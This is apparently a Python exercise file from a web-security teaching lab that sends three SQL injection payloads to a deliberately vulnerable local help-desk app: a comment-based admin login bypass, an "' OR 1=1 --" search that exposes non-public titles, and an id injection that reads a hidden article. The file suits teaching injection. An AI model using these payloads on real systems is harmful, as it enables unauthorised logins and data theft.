"""D5, part 1: three SQL injections on the help desk in vulnerable.py. Only this practice app, on your own computer.

Try them:  py web_lab.py D5 attack      You also see the SQL that the app makes out of your text.
"""
from web_lab import Browser

# 1. Log in as admin. You don't know the password, so the app always gets the wrong one: xxx
LOGIN_NAME = "admin' --"

# 2. Search for this, and the list also shows the titles that aren't public
SEARCH = "' OR 1=1 --"

# 3. Read the text of article 4, which isn't public
ARTICLE_ID = "0 OR id = 4"


def run(browser: Browser) -> None:
    print(browser.get("/search", text=SEARCH)["text"])
    print(browser.get("/article", id=ARTICLE_ID)["text"])
    print(browser.post("/login", name=LOGIN_NAME, password="xxx")["text"])
